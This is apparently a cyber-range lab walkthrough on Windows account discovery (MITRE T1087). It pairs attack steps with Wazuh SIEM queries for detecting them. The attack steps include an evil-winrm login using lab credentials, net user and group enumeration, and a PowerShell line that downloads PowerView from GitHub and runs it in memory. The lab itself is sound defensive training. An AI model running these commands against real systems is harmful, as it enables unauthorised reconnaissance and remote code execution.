## **INTRODUCTION**

In this scenario, we will cover how to perform and detect Account Discovery techniques against a Windows target. The scenario is laid out in a format where you shall do the attacks and look for the logs in the SIEM.

> Account Discovery is whereby adversaries may attempt to get a listing of valid accounts, usernames, or email addresses on a system or within a compromised environment. This information can help adversaries determine which accounts exist, which can aid in follow-on behavior such as brute-forcing, spear-phishing attacks, or account takeovers.
> 
> Source: [_https://attack.mitre.org/techniques/T1087/_](https://attack.mitre.org/techniques/T1087/)

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM to receive reverse connections.

Browser-based access is provided via the web service for GUI and SSH service for webshell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.211|rangeadmin|password_CR1|
|Wazuh/ELK|192.168.125.50|||

For VPN access steps see the Rules section.

## **Accessing the Target**

Access the Kali Machine via RDP, open the terminal, and type the following command to connect to the WinRM port of the target (DC01):

```
evil-winrm -i 192.168.125.25 -u rangeadmin -p 'password_CR1'
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/01eb4ad8_1.png)

Once we have a shell on the target we shall perform some Account Discovery techniques.

## **Accessing the SIEM (Security Event Logs)**

In this scenario, we shall be using Wazuh as a Security Information and Event Management (SIEM) utility and focusing on the Windows Event logs primarily to detect the attacks laid out from the Security Events logs.

Open the Kibana Service on the SIEM and click on the menu icon as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f5fe2aaf_wazuh01.png)

Click on Wazuh as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/6eefdb2f_wazuh02.png)

Once the dashboard loads, click on the arrow as shown below to display the Wazuh modules:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/4e5bf2a5_wazuh03.png)

Click on Security Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/fa203176_wazuh04.png)

On the Security Events dashboard click on Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/add1f4b6_wazuh05.png)

We should be able to access the Event logs for our detection phase of each attack.

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/e07ddfea_wazuh06.png)

Since we shall be doing the attacks and looking for the logs immediately after execution, we can reduce the period to 15 minutes to lessen the number of logs. Click on the time range:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/851cea3c_wazuh07.png)

Change the period to 15 Minutes and click on Update:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f8aec6cc_wazuh08.png)

We are now ready to proceed with the attacks.

## **T1087.001: Local Account**

> Adversaries may attempt to get a listing of local system accounts. This information can help adversaries determine which local accounts exist on a system to aid in follow-on behavior.
> 
> Source: [_https://attack.mitre.org/techniques/T1087/001/_](https://attack.mitre.org/techniques/T1087/001/)

### Attack

From the shell we got on the Kali Machine, we shall perform local user account and group discovery using the Windows utility called **net**. On the shell execute the following command:

```
net user
net localgroup
```

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/e7e9b0ee_evil-winrm01-01.png)![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/2db6ba01_evil-winrm01-02.png)

### Detection

As the above attack uses the inbuilt utility **net** to check the users and groups on the workstation, we can look for Process Create events. On the Security Events dashboard, we can filter for **Windows Event ID 1 (Process Create Event)** on DC01.

```
agent.name: "dc01" and data.win.system.eventID: "1"
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/d9198e39_wazuh01-02.png)![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/e1e485db_wazuh01-01.png)

We can see that the **net1.exe** binary was invoked by the **net.exe** binary to perform both the user check as well as the local group check.

We can go in and view the event system message field of the logs for more information:

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/ae9ac397_wazuh01-03.png)![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/35746b09_wazuh01-05.png)

## **T1087.002: Domain Account**

> Adversaries may attempt to get a listing of domain accounts. This information can help adversaries determine which domain accounts exist to aid in follow-on behavior such as targeting specific accounts which possess particular privileges.
> 
> Source: [_https://attack.mitre.org/techniques/T1087/002/_](https://attack.mitre.org/techniques/T1087/002/)

From the shell we got on the Kali Machine, we will use the inbuilt Windows **net** utility to discover. Type the following command:

```
net user /domain
net group /domain
```

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/b3f742e2_20-netdomainuser.png)![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/21d037ce_20-netdomaingroup.png)

### Detection

As the above attack uses the inbuilt utility **net** to check the users and groups on the workstation, we can look for Process Create events. On the Security Events dashboard, we can filter for **Windows Event ID 1 (Process Create Event)** on DC01.

```
agent.name: "dc01" and data.win.system.eventID: "1"
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/d9198e39_wazuh01-02.png)![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/01b9fb03_10-netuser.png)

We can see that the **net.exe** binary invoked the **net1.exe** binary to perform the domain user and domain group checks.

We can go in and view the event system message field of the logs for more information:

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/0797996f_11-netdomainuser.png)![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/e6eba8f3_12-netdomaingroup.png)

We can also use the well-known Powershell script called **PowerView** to enumerate the domain. On the shell execute the following command:

```
iex(new-object net.webclient).downloadstring('http://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')
Get-DomainUser
```

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/eed66e0f_2024-09-04_16-54.png)

### Detection

The above attack leverages the function of in-memory execution of code in PowerShell by loading the script and executing enumeration commands. We can look at PowerShell script blocks that record commands executed on the endpoint. On the Security Events dashboard, we can filter for **Windows Event ID 4104 (Script Block Logging)** on DC01 to identify suspicious PowerShell execution.

```
agent.name: "dc01" and data.win.system.eventID: "4104"
```

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/fcd8eccf_01-1-powerview-eventid4104.png)![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/f7f31493_02-1-powerview-eventid4104.png)

Looking through the log entries we can look for one with the rule description of **Possible Powerview enumeration** and script block text containing **Get-DomainUser.**

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/534f54e0_02-powerview-eventid4104.png)

Inspecting the log entry, we can see that the rule matches that for Domain Account Discovery T1087.002:

![](https://cdn.cyberranges.com/public/user/6686e4411db171001b2dfb65/13b18f2c_03-powerview-eventid4104.png)

##   
  
**CONCLUSION**

This brings us to an end to this scenario looking into how attackers perform some Account Discovery techniques and how one can detect them.